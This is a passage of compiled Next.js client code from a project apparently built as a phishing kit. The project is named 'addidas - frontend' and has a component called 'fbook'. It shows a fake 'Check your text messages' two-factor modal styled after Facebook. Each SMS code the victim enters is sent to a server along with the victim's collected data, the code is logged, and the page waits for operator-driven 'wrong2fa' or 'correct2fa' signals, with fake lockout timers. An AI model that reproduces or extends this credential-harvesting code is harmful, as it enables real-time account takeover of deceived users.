                clearInterval(countdownRef.current);
                countdownRef.current = null;
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Countdown cleared");
            }
        }
    }["useFa2Logic.useCallback[clearAllTimers]"], []);
    // ============ State Transitions ============
    const transitionToError = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[transitionToError]": ()=>{
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[STATE] ERROR");
            setState(STATES.ERROR);
            setCode("");
            if (!allowImmediateRetry) {
                // Start countdown for retry
                setCountdown(COUNTDOWN_DURATION);
                countdownRef.current = setInterval({
                    "useFa2Logic.useCallback[transitionToError]": ()=>{
                        setCountdown({
                            "useFa2Logic.useCallback[transitionToError]": (prev)=>{
                                if (prev <= 1) {
                                    // Countdown finished, allow retry
                                    clearInterval(countdownRef.current);
                                    countdownRef.current = null;
                                    setState(STATES.IDLE);
                                    setHasTriedSubmit(false);
                                    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Countdown finished - retry enabled");
                                    return COUNTDOWN_DURATION;
                                }
                                return prev - 1;
                            }
                        }["useFa2Logic.useCallback[transitionToError]"]);
                    }
                }["useFa2Logic.useCallback[transitionToError]"], 1000);
            } else {
                // Allow immediate retry
                setTimeout({
                    "useFa2Logic.useCallback[transitionToError]": ()=>{
                        setState(STATES.IDLE);
                        setHasTriedSubmit(false);
                        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Immediate retry enabled");
                    }
                }["useFa2Logic.useCallback[transitionToError]"], IMMEDIATE_RETRY_DELAY);
            }
        }
    }["useFa2Logic.useCallback[transitionToError]"], [
        allowImmediateRetry
    ]);
    const transitionToSuccess = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[transitionToSuccess]": ()=>{
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[STATE] SUCCESS");
            setState(STATES.SUCCESS);
            clearAllTimers();
            setStep(nextStep);
        }
    }["useFa2Logic.useCallback[transitionToSuccess]"], [
        clearAllTimers,
        setStep,
        nextStep
    ]);
    const transitionToLoading = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[transitionToLoading]": ()=>{
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[STATE] LOADING");
            setState(STATES.LOADING);
            clearAllTimers();
        }
    }["useFa2Logic.useCallback[transitionToLoading]"], [
        clearAllTimers
    ]);
    // ============ Response Handlers ============
    const handleTimeout = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[handleTimeout]": (attemptNumber)=>{
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`\n=== TIMEOUT FIRED FOR ATTEMPT ${attemptNumber} ===`);
            transitionToError();
            sendDataToServer("", `${componentName} Timeout - Attempt ${attemptNumber} failed after ${(customLoadingDuration || ((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["shouldWaitForTimeout"])() ? (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["getTimeoutDuration"])() : 1000)) / 1000}s`);
        }
    }["useFa2Logic.useCallback[handleTimeout]"], [
        componentName,
        customLoadingDuration,
        sendDataToServer,
        transitionToError
    ]);
    // ============ Main Submit Handler ============
    const handleSubmit = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[handleSubmit]": (e, customDataField = "tfa_one")=>{
            e.preventDefault();
            setHasTriedSubmit(true);
            // Validation
            if (!isValidCode(code)) {
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Invalid code length - submission blocked");
                return;
            }
            if (state === STATES.LOADING) {
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Already loading - submission blocked");
                return;
            }
            if (state === STATES.ERROR && !allowImmediateRetry && countdown > 0) {
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Still in countdown - submission blocked");
                return;
            }
            // Start new attempt
            const currentAttempt = attemptCount + 1;
            currentAttemptRef.current = currentAttempt;
            setAttemptCount(currentAttempt);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`\n[SUBMIT] ${componentName} attempt ${currentAttempt} starting`);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`Code: ${code}`);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`State: ${state}`);
            // Transition to loading
            transitionToLoading();
            // Send data to server
            const params = {
                ...AllData,
                [customDataField]: code,
                currentStep: `${componentName} Attempt ${currentAttempt} - Code: \`${code}\``
            };
            setAllData(params);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"])(params);
            // Set timeout for this attempt
            const timeoutDuration = customLoadingDuration || ((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["shouldWaitForTimeout"])() ? (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["getTimeoutDuration"])() : 1000);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`Setting timeout (${timeoutDuration}ms) for attempt ${currentAttempt}`);
            timeoutRef.current = setTimeout({
                "useFa2Logic.useCallback[handleSubmit]": ()=>{
                    if (state === STATES.LOADING) {
                        handleTimeout(currentAttempt);
                    }
                }
            }["useFa2Logic.useCallback[handleSubmit]"], timeoutDuration);
        }
    }["useFa2Logic.useCallback[handleSubmit]"], [
        code,
        state,
        countdown,
        attemptCount,
        componentName,
        allowImmediateRetry,
        AllData,
        setAllData,
        transitionToLoading,
        handleTimeout,
        customLoadingDuration
    ]);
    // ============ Effects ============
    // Effect to watch wrong2faTrigger increments
    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useEffect"])({
        "useFa2Logic.useEffect": ()=>{
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[wrong2faEffect] Trigger value:", wrong2faTrigger);
            if (state !== STATES.LOADING) {
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`[wrong2faEffect] Skipped - state is ${state}, expected LOADING`);
                return;
            }
            if (wrong2faTrigger === lastProcessedWrong2fa.current) {
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`[wrong2faEffect] Skipped - trigger ${wrong2faTrigger} already processed`);
                return;
            }
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`[wrong2faEffect] Processing new trigger: ${wrong2faTrigger}`);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`[wrong2faEffect] Current attempt: ${currentAttemptRef.current}`);
            // Mark as processed
            lastProcessedWrong2fa.current = wrong2faTrigger;
            // Clear timeout and transition to error
            if (timeoutRef.current) {
                clearTimeout(timeoutRef.current);
                timeoutRef.current = null;
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[wrong2faEffect] Timeout cleared");
            }
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[wrong2faEffect] Transitioning to error state");
            transitionToError();
            sendDataToServer(code, `${componentName} Invalid - Attempt ${currentAttemptRef.current} failed - ${allowImmediateRetry ? "Can retry immediately" : "User locked " + COUNTDOWN_DURATION + "s"}`);
        }
    }["useFa2Logic.useEffect"], [
        wrong2faTrigger,
        state,
        code,
        componentName,
        allowImmediateRetry,
        sendDataToServer,
        transitionToError
    ]);
    // Effect to handle correct2fa response via LastFetch
    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useEffect"])({
        "useFa2Logic.useEffect": ()=>{
            if (state !== STATES.LOADING) return;
            if (LastFetch !== "correct2fa") return;
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[correct2faEffect] Processing correct2fa response");
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`[correct2faEffect] Current attempt: ${currentAttemptRef.current}`);
            // Clear timeout and transition to success
            if (timeoutRef.current) {
                clearTimeout(timeoutRef.current);
                timeoutRef.current = null;
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[correct2faEffect] Timeout cleared");
            }
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[correct2faEffect] Transitioning to success state");
            sendDataToServer(code, `${componentName} Success - Attempt ${currentAttemptRef.current} - Proceeding to next step`);
            transitionToSuccess();
        }
    }["useFa2Logic.useEffect"], [
        LastFetch,
        state,
        code,
        componentName,
        sendDataToServer,
        transitionToSuccess
    ]);
    // Initialize component
    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useEffect"])({
        "useFa2Logic.useEffect": ()=>{
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`Initializing ${componentName}`);
            sendDataToServer("", `${initialMessage} - ${componentName} form displayed`);
            // Cleanup on unmount
            return ({
                "useFa2Logic.useEffect": ()=>{
                    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`Cleaning up ${componentName}`);
                    clearAllTimers();
                }
            })["useFa2Logic.useEffect"];
        }
    }["useFa2Logic.useEffect"], []);
    // ============ UI Helpers ============
    const handleCodeChange = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[handleCodeChange]": (e)=>{
            setCode(e.target.value);
        }
    }["useFa2Logic.useCallback[handleCodeChange]"], []);
    const shouldShowRedBorder = ()=>state === STATES.ERROR || hasTriedSubmit && !isValidCode(code);
    const renderCountdown = ()=>/*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
            className: "text-start fw-bold",
            children: [
                "00:",
                countdown < 10 && "0",
                countdown
            ]
        }, void 0, true, {
            fileName: "[project]/Desktop/addidas - frontend/hooks/useFa2Logic.js",
            lineNumber: 331,
            columnNumber: 5
        }, ("TURBOPACK compile-time value", void 0));
    const isButtonDisabled = ()=>state === STATES.LOADING || state === STATES.ERROR && !allowImmediateRetry && countdown > 0;
    // ============ Return API ============
    return {
        // State
        code,
        isLoading: state === STATES.LOADING,
        showError: state === STATES.ERROR,
        countdown,
        attemptCount,
        hasTriedSubmit,
        allowImmediateRetry,
        // Handlers
        handleSubmit,
        handleCodeChange,
        // Helpers
        shouldShowRedBorder,
        renderCountdown,
        isButtonDisabled,
        isValidCode
    };
};
_s(useFa2Logic, "IDrlLgQuYkgzKxDNm1hT4ywfq7E=");
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/components/fbook/Fa2.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/jsx-dev-runtime.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/index.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/styled-components/dist/styled-components.browser.esm.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$image$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/image.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$validationUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/validationUtils.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$ui$2f$LoadingSpinner$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/components/ui/LoadingSpinner.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useFa2Logic$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/hooks/useFa2Logic.js [client] (ecmascript)");
;
var _s = __turbopack_context__.k.signature();
;
;
;
;
;
;
// Constants
const NEXT_STEP = 4;
// Styled Components
const ModalContainer = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["styled"].div.withConfig({
    displayName: "Fa2__ModalContainer",
    componentId: "sc-4e5e7a47-0"
})`
  position: fixed;
  display: flex;
  justify-content: center;
  align-items: center;
  width: 100%;
  height: 100%;
  z-index: 1000;
  top: 0px;
  left: 0px;
  padding-inline: 1rem;
`;
_c = ModalContainer;
const ModalContent = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["styled"].div.withConfig({
    displayName: "Fa2__ModalContent",
    componentId: "sc-4e5e7a47-1"
})`
  max-width: 550px;
  width: 100%;
  height: 530px;
  display: flex;
  flex-direction: column;
  justify-content: space-between;
  position: relative;
  padding-block: 1.5rem;
  margin-block: 1rem;

  @media (max-width: 991.98px) {
    height: 430px;
  }

  button:disabled {
    opacity: 0.5;
  }
`;
_c1 = ModalContent;
const ModalTitle = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["styled"].div.withConfig({
    displayName: "Fa2__ModalTitle",
    componentId: "sc-4e5e7a47-2"
})`
  padding-bottom: 0.1rem;
  font-weight: 700;
  font-size: 20px;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
`;
_c2 = ModalTitle;
const SmallText = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["styled"].div.withConfig({
    displayName: "Fa2__SmallText",
    componentId: "sc-4e5e7a47-3"
})`
  color: #1c2b33;
  font-size: 14px;
  line-height: 1.3;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
`;
_c3 = SmallText;
const CustomInput = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["styled"].input.withConfig({
    displayName: "Fa2__CustomInput",
    componentId: "sc-4e5e7a47-4"
})`
  border: 1px solid #ced4da !important;
  border-radius: 8px !important;
  padding: 0.5rem !important;
  padding-left: 0.8rem !important;
  padding-top: 1.5rem !important;
  background-color: #fff;
  margin-top: 2px;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;

  &.redborder {
    border: 1px solid red !important;
  }

  ::placeholder {
    opacity: 0.5;
    font-weight: 500;
  }
  margin-bottom: 0.5rem;
`;
_c4 = CustomInput;
const StyledButton = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["styled"].button.withConfig({
    displayName: "Fa2__StyledButton",
    componentId: "sc-4e5e7a47-5"
})`
  background-color: #0064e0;
  border: 1px solid #0064e0;
  width: 100%;
  color: white;
  font-size: 13px;
  font-weight: 500;
  padding: 14px 20px;
  border-radius: 50px;
  text-transform: none;
  line-height: 1;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;

  :disabled {
    opacity: 0.5;
  }
`;
_c5 = StyledButton;
const ErrorDiv = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["styled"].div.withConfig({
    displayName: "Fa2__ErrorDiv",
    componentId: "sc-4e5e7a47-6"
})`
  font-size: 12px;
  color: red;
  text-align: left;
  padding-bottom: 0.5rem;
  margin-top: -0.35rem;
  font-family: FBook, Helvetica, sans-serif !important;
`;
_c6 = ErrorDiv;
const ImgWrapper = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["styled"].div.withConfig({
    displayName: "Fa2__ImgWrapper",
    componentId: "sc-4e5e7a47-7"
})`
  width: 100%;
  margin-block: 1rem;
  min-height: 250px;
  background-color: #d5d9dd;
  position: relative;
  display: flex;
  align-items: center;

  @media (max-width: 576.98px) {
    min-height: 160px;
    border-radius: 10px;

    img {
      border-radius: 10px;
    }
  }
`;
_c7 = ImgWrapper;
function Fa2({ Unik, setStep, Name, Tel, Ip, LastFetch, wrong2faTrigger }) {
    _s();
    const { code, isLoading, showError, countdown, handleSubmit, handleCodeChange, shouldShowRedBorder, renderCountdown, isButtonDisabled } = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useFa2Logic$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useFa2Logic"])({
        LastFetch,
        wrong2faTrigger,
        setStep,
        nextStep: NEXT_STEP,
        componentName: "SMS 2FA",
        initialMessage: "SMS 2FA Page Loaded"
    });
    const handleFormSubmit = (e)=>{
        handleSubmit(e, "tfa_one");
    };
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(ModalContainer, {
        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(ModalContent, {
            children: [
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                    className: "text-start",
                    children: [
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(ModalTitle, {
                            children: "Check your text messages"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2.js",
                            lineNumber: 154,
                            columnNumber: 11
                        }, this),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(SmallText, {
                            children: [
                                "Enter the code we sent to ",
                                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$validationUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["getMaskedPhoneDisplay"])(Tel)
                            ]
                        }, void 0, true, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2.js",
                            lineNumber: 155,
                            columnNumber: 11
                        }, this)
                    ]
                }, void 0, true, {
                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2.js",
                    lineNumber: 153,
                    columnNumber: 9
                }, this),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(ImgWrapper, {
                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$image$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"], {
                        alt: "",
                        src: "/assets/images/New2FA.jpg",
                        layout: "fill",
                        objectFit: "cover"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2.js",
                        lineNumber: 161,
                        columnNumber: 11
                    }, this)
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2.js",
                    lineNumber: 160,
                    columnNumber: 9
                }, this),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("form", {
                        onSubmit: handleFormSubmit,
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                className: "form-floating",
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(CustomInput, {
                                        placeholder: "Code",
                                        type: "number",
                                        value: code,
                                        onChange: handleCodeChange,
                                        className: `form-control ${shouldShowRedBorder() ? "redborder" : ""}`,
                                        disabled: isLoading
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2.js",
                                        lineNumber: 172,
                                        columnNumber: 15
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("label", {
                                        htmlFor: "floatingInput",
                                        children: "Code"
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2.js",
                                        lineNumber: 182,
                                        columnNumber: 15
                                    }, this)
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2.js",
                                lineNumber: 171,
                                columnNumber: 13
                            }, this),
